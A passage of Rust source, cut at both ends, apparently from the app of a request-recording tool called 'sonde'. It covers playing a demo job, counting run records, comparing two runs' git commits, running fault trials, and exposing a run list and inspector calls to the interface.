            background(r.finish_program((began.0, std::time::Instant::now() - ran), code)).await
    {
        // said where the run's output is, as the CLI says it
        output.post(json!({ "data": format!("\r\nsonde: {lost}\r\n") }));
    }
    // kept in its folder's index: a later trial judges against it
    if !of_trial {
        keep_exit(&path, code);
    }
    Ok((code, path))
}

/// Why a run did not start: its recording was stopped (or the app quit)
/// between beginning and the program's start.
const STOPPED_AS_IT_BEGAN: &str = "the recording was stopped as the program started";

/// Writes `job` as the tour's file in its folder (`<data>/tour`): the folder.
fn write_tour(job: &str) -> Result<String, String> {
    let dir = sonde().paths().data_dir.join("tour");
    std::fs::create_dir_all(&dir).map_err(err_msg)?;
    std::fs::write(dir.join(sonde_core::tour::FILE), job).map_err(err_msg)?;
    Ok(dir.to_string_lossy().into_owned())
}

/// Whether `command` is the tour's job ([`sonde_core::tour::COMMAND`]) on
/// the built-in demo store: the app plays it in-process (as the CLI's
/// hidden `sonde demo-job` does), so the demo needs no program installed,
/// on any system.
fn demo_job(command: &str, endpoint: &str) -> bool {
    endpoint == "demo" && command.trim() == sonde_core::tour::COMMAND
}

/// The tour's job in `dir` played through the recording [`begin`] started,
/// each request said as output as it is answered: the exit code (1 when
/// the job's file cannot be read) and the run's file, as a program's run.
/// Under a trial's scenario too: the recording answers in the store's
/// place, as for any program.
async fn play_demo_job(
    view: JsonValue,
    dir: Option<&Path>,
    output: &Callback<JsonValue>,
    trial: Option<&str>,
) -> Result<(Option<i32>, String), String> {
    let began: Began = (chrono::Utc::now(), std::time::Instant::now());
    let post = |v: JsonValue| {
        let mut v = v;
        if let Some(t) = trial {
            v["scenario"] = json!(t);
        }
        output.post(v);
    };
    let (url, keys, writer, path) = {
        let g = RECORDING.lock();
        let Some(r) = g.as_ref() else {
            return Err(err_msg(STOPPED_AS_IT_BEGAN));
        };
        let (k, s) = r.proxy.client_keys();
        (
            r.proxy.url(),
            (k.to_string(), s.to_string()),
            r.writer.clone(),
            r.path.to_string_lossy().into_owned(),
        )
    };
    post(json!({ "started": view }));
    let file = dir.unwrap_or(Path::new(".")).join(sonde_core::tour::FILE);
    let code = match std::fs::read_to_string(&file) {
        Ok(job) => {
            let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel::<String>();
            let w = writer.clone();
            let task = background(async move {
                let app = sonde_core::tour::client(&url, &keys.0, &keys.1).map_err(err_msg)?;
                sonde_core::tour::play(
                    &app,
                    &job,
                    sonde_core::tour::FILE,
                    sonde_proxy::callers::CALLER_HEADER,
                    |line| {
                        let line = format!("{line}\r\n");
                        w.write_log(&line);
                        let _ = tx.send(line);
                    },
                )
                .await;
                Ok::<_, String>(())
            });
            while let Some(line) = rx.recv().await {
                post(json!({ "data": line }));
            }
            match task.await {
                Ok(Ok(())) => Some(0),
                Ok(Err(e)) => {
                    let said = format!("sonde: {e}\r\n");
                    writer.write_log(&said);
                    post(json!({ "data": said }));
                    Some(1)
                }
                Err(_) => Some(1),
            }
        }
        Err(e) => {
            let said = format!("{}: {e}\r\n", file.display());
            writer.write_log(&said);
            post(json!({ "data": said }));
            Some(1)
        }
    };
    let own = {
        let mut g = RECORDING.lock();
        g.take_if(|r| r.path == Path::new(&path))
    };
    if let Some(r) = own {
        let _ = background(r.finish_program(began, code)).await;
    }
    Ok((code, path))
}

/// A run's figures, kept per version of its file (a history reads many runs).
static POINTS: std::sync::LazyLock<
    Mutex<
        std::collections::HashMap<
            PathBuf,
            (
                (u64, Option<std::time::SystemTime>),
                sonde_analysis::program::RunPoint,
            ),
        >,
    >,
> = std::sync::LazyLock::new(|| Mutex::new(std::collections::HashMap::new()));

fn run_point(path: &Path) -> Option<sonde_analysis::program::RunPoint> {
    let now = stamp(path).ok()?;
    if let Some((s, p)) = POINTS.lock().get(path)
        && *s == now
    {
        return Some(p.clone());
    }
    // kept on disk too, in the folder's index: a
    // program's history reads 30 runs, and a finished run does not change
    let h = header_of(path)?;
    let (_, figures) =
        sonde_analysis::summary::figures(path, &crate::state::request_prices_for(&h.endpoint))?;
    POINTS
        .lock()
        .insert(path.to_path_buf(), (now, figures.point.clone()));
    Some(figures.point)
}

/// Each program's baseline run, by file name, as the folder's index keeps them.
fn baselines() -> std::collections::BTreeMap<String, String> {
    sonde_analysis::program::baselines(&sonde().paths().runs())
}

/// The requests in a run file: its record lines (not the header, not the
/// program's output). Counted once and then only over what was appended, so
/// listing runs does not read every file whole each time.
fn count_records(path: &Path) -> usize {
    use std::io::{Read, Seek, SeekFrom};
    let Ok(len) = std::fs::metadata(path).map(|m| m.len()) else {
        return 0;
    };
    // the file's first line tells one run from another written in its place
    let header = header_line(path);
    let (mut from, mut n, seen) = COUNTS.lock().get(path).cloned().unwrap_or((0, 0, None));
    if len < from || (from > 0 && seen != header) {
        // rewritten: count again
        (from, n) = (0, 0);
    }
    // a finished run is compressed: counted whole, once, and the count
    // kept beside it
    if len > from && sonde_analysis::run::is_compressed(path) {
        let n = sonde_analysis::summary::counted(path).map_or(0, |c| c.requests as usize);
        COUNTS.lock().insert(path.to_path_buf(), (len, n, header));
        return n;
    }
    if len > from {
        let Ok(mut f) = std::fs::File::open(path) else {
            return n;
        };
        let mut buf = Vec::with_capacity((len - from) as usize);
        if f.seek(SeekFrom::Start(from)).is_err() || f.read_to_end(&mut buf).is_err() {
            return n;
        }
        // complete lines only: the last may still be being written
        let end = buf.iter().rposition(|c| *c == b'\n').map_or(0, |i| i + 1);
        // records are the lines after the header that are not output
        let mut lines = buf[..end].split(|c| *c == b'\n');
        if from == 0 {
            lines.next();
        }
        n += lines
            .filter(|l| l.starts_with(b"{") && !l.starts_with(b"{\"log\""))
            // (nor what the program was doing: 44.0 counted those)
            .filter(|l| !sonde_analysis::vitals::Line::is(l))
            .count();
        from += end as u64;
        COUNTS.lock().insert(path.to_path_buf(), (from, n, header));
    }
    n
}

/// A finished run's requests over its time, in `SHAPE_BINS` slices: the
/// list's sparkline, from the counts kept beside it. A live run has
/// none (it is still growing).
#[cfg(test)]
const SHAPE_BINS: usize = sonde_analysis::summary::SHAPE_BINS;

fn shape_of(path: &Path) -> Vec<u32> {
    if !sonde_analysis::run::is_compressed(path) {
        return Vec::new();
    }
    sonde_analysis::summary::counted(path)
        .map(|c| c.shape)
        .unwrap_or_default()
}

fn header_line(path: &Path) -> Option<String> {
    sonde_analysis::run::header_line(path)
}

/// [`Runs::code_change`]'s work: two runs' commits, the files between
/// them, the later run's findings on their lines.
fn code_change_of(before: &str, after: &str) -> Result<JsonValue, String> {
    let a = header_of(Path::new(&before)).ok_or_else(|| err_msg("not a run"))?;
    let b = header_of(Path::new(&after)).ok_or_else(|| err_msg("not a run"))?;
    let (Some(ga), Some(gb)) = (a.git, b.git) else {
        return Err(err_msg(
            "a run without its commit: run it again in a git repository",
        ));
    };
    let hex = |c: &str| (7..=64).contains(&c.len()) && c.chars().all(|x| x.is_ascii_hexdigit());
    if !hex(&ga.commit) || !hex(&gb.commit) {
        return Err(err_msg("not a commit"));
    }
    let cwd = b
        .cwd
        .ok_or_else(|| err_msg("the run's folder is not known"))?;
    // (a folder on another machine, or a device's, is not looked at)
    let dir = sonde_analysis::code::local_dir(Path::new(&cwd))
        .ok_or_else(|| err_msg(format!("{cwd} is not there")))?;
    let git = |args: &[&str]| -> Result<String, String> {
        let o = std::process::Command::new("git")
            .arg("-C")
            .arg(&dir)
            // nothing of the repository's own config runs (a run
            // names the folder; it may be a file someone shared)
            .args(["-c", "core.quotepath=off", "-c", "core.fsmonitor=false"])
            .args(args)
            .stdin(std::process::Stdio::null())
            .output()
            .map_err(|e| err_msg(format!("git: {e}")))?;
        if !o.status.success() {
            return Err(err_msg(
                String::from_utf8_lossy(&o.stderr).trim().to_string(),
            ));
        }
        Ok(String::from_utf8_lossy(&o.stdout).into_owned())
    };
    let root = git(&["rev-parse", "--show-toplevel"])?.trim().to_string();
    let names = git(&[
        "diff",
        "--no-ext-diff",
        "--no-textconv",
        "--name-only",
        &ga.commit,
        &gb.commit,
        "--",
    ])?;
    // the later run's findings, by the file and line their requests came from
    let s = open_run(after)?;
    let obs =
        sonde_analysis::episode::observations_of(&s.header, &s.records, &episodes(&s.records));
    let rel = |file: &str| -> String {
        if !sonde_analysis::code::local_file(file) {
            return file.replace('\\', "/");
        }
        let full = dir.join(file);
        let full = full.canonicalize().unwrap_or(full);
        let r = PathBuf::from(&root);
        let r = r.canonicalize().unwrap_or(r);
        full.strip_prefix(&r)
            .map(|p| p.to_string_lossy().replace('\\', "/"))
            .unwrap_or_else(|_| file.replace('\\', "/"))
    };
    let mut notes: std::collections::BTreeMap<String, Vec<(u32, String)>> = Default::default();
    for o in &obs {
        for c in &o.callers {
            if let Some((file, line)) = sonde_proxy::callers::code_place(&c.place) {
                notes
                    .entry(rel(&file))
                    .or_default()
                    .push((line, o.text.clone()));
            }
        }
    }
    let mut changed: Vec<&str> = names.lines().filter(|l| !l.is_empty()).collect();
    changed.sort_by_key(|f| !notes.contains_key(*f));
    let show = |rev: &str, f: &str| -> String {
        git(&["show", "--no-textconv", &format!("{rev}:{f}")])
            .map(|t| t.chars().take(200_000).collect())
            .unwrap_or_default()
    };
    let files: Vec<JsonValue> = changed
        .iter()
        .take(6)
        .map(|f| {
            json!({
                "path": f,
                "old": show(&ga.commit, f),
                "new": show(&gb.commit, f),
                "notes": notes.get(*f).map(|n| n.iter().map(|(l, t)| json!({ "line": l, "text": t })).collect::<Vec<_>>()).unwrap_or_default(),
            })
        })
        .collect();
    Ok(json!({
        "from": ga.commit,
        "to": gb.commit,
        "files": files,
        "more": changed.len().saturating_sub(6),
    }))
}

/// What `records` rely on beside how each store their program was replayed on
/// answered ([`Runs::coverage`]): the replays kept in `dir`, the newest of a
/// store, in the stores' order. `header` and `records` are of a run of the
/// program, or of a replay of one.
fn coverage_of(header: &RunHeader, records: &[reqlog::Record], dir: &Path) -> JsonValue {
    // (a replay's program is the one it replays)
    let key = |h: &RunHeader| {
        let mut of = h.clone();
        if let Some(c) = h
            .command
            .as_deref()
            .and_then(|c| c.strip_prefix("replay of "))
        {
            of.command = Some(c.to_string());
        }
        sonde_analysis::program::key_of(&of)
    };
    let Some(program) = key(header) else {
        return JsonValue::Null;
    };
    let index = sonde_analysis::index::of(dir);
    let mut stores: std::collections::BTreeMap<String, (RunHeader, PathBuf, JsonValue)> =
        Default::default();
    for (name, entry) in &index.runs {
        // (a program that relies on nothing beyond its requests has no
        // `relies`: those are what the replay tried)
        if entry.relies.is_none() && entry.tried.is_none() {
            continue;
        }
        let path = dir.join(name);
        let Some(h) = header_of(&path) else { continue };
        if key(&h).as_deref() != Some(program.as_str())
            || stores
                .get(&h.endpoint)
                .is_some_and(|(kept, ..)| kept.created >= h.created)
        {
            continue;
        }
        let relied: Vec<probes::relies::Relied> = (entry.relies.clone())
            .and_then(|v| serde_json::from_value(v).ok())
            .unwrap_or_default();
        let number = |k: &str| {
            entry
                .tried
                .as_ref()
                .and_then(|t| t[k].as_u64())
                .unwrap_or_default() as usize
        };
        // (a replay kept before 46.0 says not how many were answered otherwise)
        let fit = entry
            .tried
            .as_ref()
            .filter(|t| t["differ"].is_u64())
            .map(|_| {
                let asked = probes::relies::Asked {
                    requests: number("requests"),
                    compared: number("compared"),
                    differ: number("differ"),
                };
                probes::relies::fit(&relied, &h.endpoint, asked)
            });
        let said = json!({
            "endpoint": h.endpoint,
            "run": path.to_string_lossy(),
            "created": h.created,
            "fit": fit,
            "relies": relied,
            "compared": entry.tried.as_ref().map(|_| number("compared")),
            "differ": entry.tried.as_ref().and_then(|t| t["differ"].as_u64()),
        });
        stores.insert(h.endpoint.clone(), (h, path, said));
    }
    if stores.is_empty() {
        return JsonValue::Null;
    }
    json!({
        // each with its title, and no verdict of any store's
        "relies": probes::relies::unasked(&probes::relies::relied_on(records)),
        "stores": stores.into_values().map(|(.., said)| said).collect::<Vec<_>>(),
    })
}

pub(crate) fn header_of(path: &Path) -> Option<RunHeader> {
    serde_json::from_str(&header_line(path)?).ok()
}

fn shell_exports(set: &[(String, String)], unset: &[String]) -> String {
    let mut s = String::new();
    for k in unset {
        s.push_str(&format!("unset {k}\n"));
    }
    for (k, v) in set {
        let plain = !v.is_empty()
            && v.bytes().all(|b| {
                b.is_ascii_alphanumeric()
                    || matches!(b, b'/' | b'.' | b':' | b'_' | b'-' | b'+' | b'=')
            });
        if plain {
            s.push_str(&format!("export {k}={v}\n"));
        } else {
            let quoted = v.replace('\'', "'\\''");
            s.push_str(&format!("export {k}='{quoted}'\n"));
        }
    }
    s
}

/// The requests of `bucket`/`key` in a run, in time order, each with
/// the operation it belongs to.
fn key_history_of(s: &RunFile, a: &Analysis, bucket: &str, key: &str) -> Vec<JsonValue> {
    let mut rows: Vec<&reqlog::Record> = s
        .records
        .iter()
        .filter(|r| r.key.as_deref() == Some(key) && r.bucket.as_deref().unwrap_or("") == bucket)
        .collect();
    rows.sort_by_key(|r| (r.time, r.id));
    rows.into_iter()
        .map(|r| {
            let mut v = to_json(r.summary());
            v["operationIndex"] = json!(a.episode_of(r.id));
            v
        })
        .collect()
}

/// The SDK call a request was an attempt of (`amz-sdk-invocation-id`).
fn call_of(r: &reqlog::Record) -> Option<String> {
    r.request_headers()
        .iter()
        .find(|h| h.name.eq_ignore_ascii_case("amz-sdk-invocation-id"))
        .map(|h| h.value.trim().to_string())
        .filter(|v| !v.is_empty())
}

/// [`Runs::request_context`]: the request's attempts and its object's
/// coverage. A run kept lean holds no SDK's attempt headers in memory: its
/// attempts are read from its file, the one call's alone.
fn request_context_of(path: &str, id: u64) -> Result<JsonValue, String> {
    let (s, lean) = cached_run(path)?;
    let Some(target) = full_record(path, id)? else {
        return Ok(json!({ "attempts": [], "coverage": null }));
    };
    let attempts = match call_of(&target) {
        None => Vec::new(),
        Some(_) if !lean => sonde_analysis::request::attempts(&target, s.records.iter()),
        Some(call) => {
            let mut same: Vec<reqlog::Record> = Vec::new();
            sonde_analysis::share::each_record(Path::new(path), s.afresh, &mut |r| {
                if call_of(&r).as_deref() == Some(call.as_str()) {
                    same.push(r);
                }
                Ok(())
            })
            .map_err(err_msg)?;
            sonde_analysis::request::attempts(&target, same.iter())
        }
    };
    let coverage = sonde_analysis::request::coverage(&target, s.records.iter());
    Ok(json!({ "attempts": to_json(attempts), "coverage": to_json(coverage) }))
}

/// Why a trial is not run where every run would write to one place.
const SHARES_PLACE: &str = "no trial: the program writes, and neither {trial} in its command nor SONDE_TRIAL in its keys gives each run a place of its own (under a fault it would write where this run wrote)";

/// Whether a trial of `clean` would write, run after run, to one place of
/// a store that is not the demo's (sonde's own, made anew).
fn shares_place(plan: &sonde_analysis::trial_plan::Plan, clean: &RunFile) -> bool {
    plan.shares_place && clean.header.endpoint != "demo"
}

/// Runs a trial of `clean` (the run in `file`, named `of`) under each of
/// `chosen`, as [`Runs::trial`] says; its verdicts replace the run's
/// last, and are added to its program's.
#[allow(clippy::too_many_arguments)]
async fn try_under(
    file: &Path,
    of: &str,
    clean: &RunFile,
    clean_exit: i32,
    plan: &sonde_analysis::trial_plan::Plan,
    chosen: Vec<sonde_proxy::fault::Scenario>,
    of_data: &sonde_analysis::data_trial::Plan,
    policy: &str,
    same_place: bool,
    cols: f64,
    rows: f64,
    output: &Callback<JsonValue>,
) -> Result<JsonValue, String> {
    use std::sync::atomic::Ordering::SeqCst;
    if LAUNCHING.load(SeqCst)
        || RUNNING.lock().is_some()
        || RECORDING.lock().is_some()
        || TRYING.swap(true, SeqCst)
    {
        return Err(busy());
    }
    struct Trying;
    impl Drop for Trying {
        fn drop(&mut self) {
            TRYING.store(false, std::sync::atomic::Ordering::SeqCst);
            TRIAL_OF.lock().take();
        }
    }
    let _trying = Trying;
    TRIAL_STOPPED.store(false, SeqCst);
    *TRIAL_OF.lock() = Some(file.to_path_buf());
    let path = file.to_string_lossy().into_owned();
    let file = file.to_path_buf();
    let of = of.to_string();
    let policy = policy.to_string();
    // each run may remove what the clean run made, and what is under its
    // own `{trial}` place
    let made = Arc::new(sonde_proxy::Made::of(&clean.records));
    let words: Vec<String> = plan
        .command
        .split_whitespace()
        .map(|w| w.trim_matches(['"', '\'']).to_string())
        .collect();
    for name in std::iter::once("clean").chain(chosen.iter().map(|s| s.name.as_str())) {
        for place in sonde_analysis::trial::places(&words, name) {
            made.own_place(&place);
        }
    }
    // a program that reads SONDE_TRIAL, as far as its clean run shows: each
    // run under a fault is held to the keys that name it
    let held = plan.place == sonde_analysis::trial_plan::Place::Seen && !same_place;
    // a new trial replaces the last one's verdicts and runs
    let mut trying = sonde_analysis::trial::Trying::begin(&file, &clean.header).map_err(err_msg)?;
    let own = data::own_store(clean).await?;
    for scenario in chosen {
        made.keep_to(held.then_some(scenario.name.as_str()));
        // stopped between two scenarios: the next does not run
        if TRIAL_STOPPED.load(SeqCst) {
            trying.cancel();
            return Ok(json!({ "path": path, "trials": [], "cancelled": true }));
        }
        output.post(trial_event(&scenario.name, None));
        // (from where the clean run started: what that one wrote is no work
        // this one has done, 47.0)
        if let Some(own) = &own {
            own.restore();
        }
        let under = Under {
            client: own.as_ref().map(|o| o.client.clone()),
            path: trying.path(&scenario),
            of: of.clone(),
            scenario: scenario.clone(),
            made: made.clone(),
            crash: None,
            aim: None,
        };
        let ran = run_recorded(
            &plan.command,
            plan.cwd.as_deref(),
            clean.header.endpoint.clone(),
            policy.clone(),
            cols,
            rows,
            output,
            Some(under),
            false,
        )
        .await;
        let stopped = TRIAL_STOPPED.load(SeqCst);
        let (exit, run_path) = match ran {
            Ok(x) if !stopped => x,
            other => {
                trying.cancel();
                return match other {
                    Err(e) if !stopped => Err(e),
                    _ => Ok(json!({ "path": path, "trials": [], "cancelled": true })),
                };
            }
        };
        let run = open_run(&run_path)?;
        let t = trying.judge(
            &scenario,
            &clean.records,
            clean_exit,
            Path::new(&run_path),
            &run.records,
            exit.unwrap_or(1),
        );
        // its run by its path, as the app opens it; its history comes with
        // the trial's end, from what was kept
        let t = sonde_analysis::trial::Trial {
            run: Some(run_path.clone()),
            history: Vec::new(),
            ..t.clone()
        };
        output.post(trial_event(&scenario.name, Some(&t)));
    }
    let tried = data::run(
        data::Tried {
            file: file.clone(),
            of,
            command: plan.command.clone(),
            cwd: plan.cwd.clone(),
            policy,
            words,
        },
        of_data,
        own,
        clean,
        trying,
        output,
    )
    .await?;
    let Some((trying, notes)) = tried else {
        return Ok(json!({ "path": path, "trials": [], "cancelled": true }));
    };
    trying.finish().map_err(err_msg)?;
    // each with what it was before ("broke on 12 Nov, survived since")
    let trials = trials_of(&file);
    Ok(json!({ "path": path, "trials": trials, "cancelled": false, "notes": notes }))
}

/// The run at `path` as the folder `dir` lists it: one of its own (its
/// file in `dir`, and its file name) or one written elsewhere (`-o`) that
/// the folder lists by its whole path (that path, as listed); any other file
/// is none, with [`own_run_in`]'s refusal.
fn listed_run(dir: &Path, path: &str) -> Result<(PathBuf, String), String> {
    match own_run_in(dir, path) {
        Ok(name) => Ok((dir.join(&name), name)),
        Err(e) => {
            let at = Path::new(path).canonicalize().map_err(|_| e.clone())?;
            sonde_analysis::index::elsewhere(dir)
                .into_iter()
                .find(|p| p.canonicalize().ok().as_ref() == Some(&at))
                .map(|p| (at, p.to_string_lossy().into_owned()))
                .ok_or(e)
        }
    }
}

/// How the folder `dir`'s index names the run at `path` as a baseline
/// ([`listed_run`]): a run of the folder by its file name, one written
/// elsewhere by its whole path.
fn baseline_name(dir: &Path, path: &str) -> Result<String, String> {
    listed_run(dir, path).map(|(_, name)| name)
}

/// [`Runs::import_path`]'s work, on the thread it is called on.
fn import_file(path: &str) -> Result<String, String> {
    if let Ok((own, _)) = own_run(path) {
        return Ok(own.to_string_lossy().into_owned());
    }
    let dir = sonde().paths().runs();
    match opened_in_place(&dir, Path::new(path)) {
        Some(p) => Ok(p),
        None => import_file_in(&dir, Path::new(path)),
    }
}

/// The run at `from` as it is, when it is one this sonde recorded with
/// `-o` and still the file it wrote ([`origin_in`] `dir`): listed with
/// the folder's runs already, it opens there as it does from the list,
/// not as an import's copy of itself (from elsewhere, and listed twice).
fn opened_in_place(dir: &Path, from: &Path) -> Option<String> {
    (origin_in(dir, from) == Origin::Recorded)
        .then(|| from.canonicalize().ok())
        .flatten()
        .map(|p| p.to_string_lossy().into_owned())
}

/// The first list of runs, read on a thread of its own as the module
/// loads ([`prefetch`]): the folder's scan and its sidecars are read while
/// the app's script is evaluated, not on the engine thread before its
/// first frame.
/// (Taken only while fresh: a list read longer ago than [`FIRST_FRESH`] is
/// read again.)
static FIRST_LIST: Mutex<Option<(std::time::Instant, std::thread::JoinHandle<JsonValue>)>> =
    Mutex::new(None);
const FIRST_FRESH: std::time::Duration = std::time::Duration::from_secs(5);

/// Starts reading the runs (and opening the configuration, which that
/// reads) on a thread of its own; [`Runs::list`]'s next call takes it.
pub fn prefetch() {
    if let Ok(h) = std::thread::Builder::new()
        .name("sonde-runs".into())
        .spawn(list_now)
    {
        *FIRST_LIST.lock() = Some((std::time::Instant::now(), h));
    }
}

/// The runs, read now ([`Runs::list`]).
fn list_now() -> JsonValue {
    let dir = sonde().paths().runs();
    let live = RECORDING.lock().as_ref().map(|r| r.path.clone());
    let mut out: Vec<(String, JsonValue)> = Vec::new();
    let titles = titles();
    // its own runs, and those written elsewhere with `-o` (an agent's)
    {
        for (p, elsewhere) in sonde_analysis::index::runs(&dir) {
            if p.extension().and_then(|x| x.to_str()) != Some("sonde") {
                continue;
            }
            // a finished run is listed from the counts kept beside
            // it: never read whole to be listed
            let counted = sonde_analysis::run::is_compressed(&p)
                .then(|| sonde_analysis::summary::counted(&p))
                .flatten();
            let mut row = match counted {
                Some(c) => json!({
                    "created": c.created.to_rfc3339(),
                    "endpoint": c.endpoint,
                    "command": c.command,
                    "requests": c.requests,
                    "shape": c.shape,
                    "seconds": c.seconds,
                    "errors": c.errors,
                    "program": c.name.or(c.program),
                    "clients": c.clients,
                    // how many findings it had, once it has been read:
                    // the sidebar says what the next run fixed
                    "findings": c.figures.map(|f| f.point.findings),
                }),
                None => {
                    let Some(h) = header_of(&p) else { continue };
                    json!({
                        "created": h.created.to_rfc3339(),
                        "endpoint": h.endpoint,
                        "command": h.command,
                        "requests": count_records(&p),
                        "shape": shape_of(&p),
                        "program": h.name.clone().or_else(|| sonde_analysis::program::key_of(&h)),
                    })
                }
            };
            let created = row["created"].as_str().unwrap_or_default().to_string();
            row["path"] = json!(p.to_string_lossy());
            row["name"] = json!(p.file_name().map(|n| n.to_string_lossy().into_owned()));
            // (titles are given to the folder's own runs, by file name)
            row["title"] = json!(
                p.file_name()
                    .filter(|_| !elsewhere)
                    .and_then(|n| titles.get(&*n.to_string_lossy()))
            );
            row["live"] = json!(live.as_deref() == Some(p.as_path()));
            if elsewhere {
                row["elsewhere"] = json!(true);
            }
            // a run that was tried says how it stood (the small
            // verdicts file, not the trials' runs)
            let marks = trial_marks(&p);
            if !marks.is_empty() {
                row["trials"] = JsonValue::Array(marks);
            }
            out.push((created, row));
        }
    }
    out.sort_by(|a, b| b.0.cmp(&a.0));
    JsonValue::Array(out.into_iter().map(|(_, v)| v).collect())
}

/// Recorded runs and the live recording, as TSX calls them.
#[module]
pub struct Runs;

#[module]
impl Runs {
    /// The runs in the data directory and those written elsewhere with
    /// `-o` (`elsewhere`), newest first. The app's first list is the one
    /// [`prefetch`] read while its script was being evaluated.
    pub fn list() -> JsonValue {
        let first = FIRST_LIST.lock().take();
        if let Some((at, h)) = first {
            // (joined either way: a stale one's thread is not left behind)
            if let (Ok(list), true) = (h.join(), at.elapsed() < FIRST_FRESH) {
                return list;
            }
        }
        list_now()
    }

    /// A run as a window opens it: its header, summary, signals,
    /// profile and findings, the notes said once, and the first page of its
    /// operations with how many there are (`operationsTotal`). Read and
    /// analysed off the interface's thread, once per version of the file.
    pub async fn view(path: String) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || view_of(&path))
            .await
            .map_err(err_msg)?
    }

    /// The requests that started in a stretch of a run (`from_ms` to
    /// `to_ms` after its first request's start), reckoned as a run of
    /// their own: `{ summary, profile, signals }`, its slices its own and its
    /// times the run's (`startMs`) — what the Time pane draws while a
    /// stretch is chosen, its charts over time in the stretch's own detail,
    /// so every chart follows the selection. Off the interface's thread.
    pub async fn stretch(path: String, from_ms: f64, to_ms: f64) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            let s = open_run(&path)?;
            Ok(stretch_of(
                &s.records,
                &crate::state::request_prices_for(&s.header.endpoint),
                from_ms,
                to_ms,
            ))
        })
        .await
        .map_err(err_msg)?
    }

    /// A range of a run's operations, sorted and narrowed as the table
    /// asks: `{ total, offset, rows }`.
    /// `stamp`, here and in what follows: the view's (`stamp`), so that a
    /// file written again since is refused (`kind: "changed"`), not read
    /// as though it were the one shown; none for a run still recorded.
    pub async fn episodes(
        path: String,
        query: JsonValue,
        stamp: Option<String>,
    ) -> Result<JsonValue, String> {
        let q = query_of(query)?;
        tokio::task::spawn_blocking(move || Ok(analysis_at(&path, stamp.as_deref())?.1.page(&q)))
            .await
            .map_err(err_msg)?
    }

    /// One operation, with every one of its requests' ids.
    pub fn episode(path: String, index: f64, stamp: Option<String>) -> Result<JsonValue, String> {
        Ok(to_json(
            analysis_shown(&path, stamp.as_deref())?
                .1
                .episode(index as usize),
        ))
    }

    /// The operation a request belongs to (its index).
    pub fn episode_of(
        path: String,
        record_id: f64,
        stamp: Option<String>,
    ) -> Result<Option<f64>, String> {
        Ok(analysis_shown(&path, stamp.as_deref())?
            .1
            .episode_of(record_id as u64)
            .map(|i| i as f64))
    }

    /// The row the table shows an operation at under a query; -1 when the
    /// query leaves it out.
    pub fn episode_row(
        path: String,
        query: JsonValue,
        index: f64,
        stamp: Option<String>,
    ) -> Result<f64, String> {
        Ok(analysis_shown(&path, stamp.as_deref())?
            .1
            .row_of(&query_of(query)?, index as usize)
            .map_or(-1.0, |r| r as f64))
    }

    /// The operations running at a moment (an output line's), else the nearest.
    pub fn episodes_at(
        path: String,
        time: String,
        stamp: Option<String>,
    ) -> Result<JsonValue, String> {
        let at = chrono::DateTime::parse_from_rfc3339(&time)
            .map_err(err_msg)?
            .with_timezone(&chrono::Utc);
        Ok(to_json(
            analysis_shown(&path, stamp.as_deref())?.1.episodes_at(at),
        ))
    }

    /// The version of a run's file there now (`stamp`, as a view carries
    /// it) and whether it is whole (`complete`: compressed, a finished
    /// run): what the app polls to follow a file
    /// another program writes (`sonde run -o`), a stat and a byte or two,
    /// never the file read. Null when there is no such file.
    pub fn stamp(path: String) -> JsonValue {
        let p = Path::new(&path);
        let Ok(now) = stamp(p) else {
            return JsonValue::Null;
        };
        json!({ "stamp": stamp_text(&now), "complete": whole(p, now.0) })
    }

    /// A range of the operations a finding is about (the view lists the first).
    pub fn observation_episodes(
        path: String,
        observation: f64,
        offset: f64,
        limit: f64,
    ) -> Result<JsonValue, String> {
        Ok(to_json(analysis_of(&path)?.1.finding_episodes(
            observation as usize,
            offset as usize,
            limit as usize,
        )))
    }

    /// Short rows for the records with these ids (an operation's requests).
    pub fn records(path: String, ids: Vec<f64>) -> Result<JsonValue, String> {
        let s = open_run(&path)?;
        // one pass: an operation of thousands of requests in a run of millions
        let want: std::collections::HashMap<u64, usize> = ids
            .iter()
            .enumerate()
            .map(|(i, id)| (*id as u64, i))
            .collect();
        let mut found: Vec<Option<&reqlog::Record>> = vec![None; ids.len()];
        for r in &s.records {
            if let Some(&i) = want.get(&r.id) {
                found[i] = Some(r);
            }
        }
        let rows: Vec<_> = found.into_iter().flatten().map(|r| r.summary()).collect();
        Ok(to_json(rows))
    }

    /// One record of a run, in full. Off the interface's thread: a run
    /// kept lean is read from its file up to the record.
    pub async fn record(path: String, id: f64) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || Ok(to_json(full_record(&path, id as u64)?)))
            .await
            .map_err(err_msg)?
    }

    /// The operations table split by `by` (`operation`, `prefix`, `size`,
    /// `caller`, `sdk`, `status`): each group's requests, errors, p50, p95,
    /// p99, waiting and cost, and the sentence that says where the slow and
    /// the costly requests are (`phrases`, for the reader's language).
    pub async fn split(path: String, by: String) -> Result<JsonValue, String> {
        let by = sonde_analysis::split::Dimension::parse(&by)
            .ok_or_else(|| err_msg(format!("no dimension {by:?}")))?;
        tokio::task::spawn_blocking(move || {
            let s = open_run(&path)?;
            let prices = crate::state::request_prices_for(&s.header.endpoint);
            Ok(to_json(sonde_analysis::split::split(
                &s.records, by, &prices,
            )))
        })
        .await
        .map_err(err_msg)?
    }

    /// Every request of one key in a run, whatever its operation, in
    /// time order: a request's history for the inspector. Each is the short
    /// row with `operationIndex` (the operation it belongs to, or null).
    pub async fn key_history(
        path: String,
        bucket: String,
        key: String,
    ) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            let (s, a) = analysis_of(&path)?;
            Ok(JsonValue::Array(key_history_of(&s, &a, &bucket, &key)))
        })
        .await
        .map_err(err_msg)?
    }

    /// What one request is part of, for its inspector: the attempts of the
    /// SDK call it was one of (`attempts`, empty for a call of one), and how
    /// the ranged reads of its object covered it (`coverage`, null unless
    /// it is one of two or more). Off the interface's thread.
    pub async fn request_context(path: String, id: f64) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || request_context_of(&path, id as u64))
            .await
            .map_err(err_msg)?
    }

    /// A command with every value that may be a secret hidden, as sonde
    /// keeps it and every list shows it (`TOKEN=… ./etl`): the one scrub,
    /// [`sonde_analysis::program::scrub_command`] (41.0: the app had a twin
    /// of its own, D-437). On the interface's thread: a list asks per row.
    pub fn scrub_command(command: String) -> String {
        sonde_analysis::program::scrub_command(&command)
    }

    /// What to try when `command` sent sonde nothing, as the CLI says it:
    /// `{ head, intro, ways: [{ id, client, how }], keys }`, each a phrase;
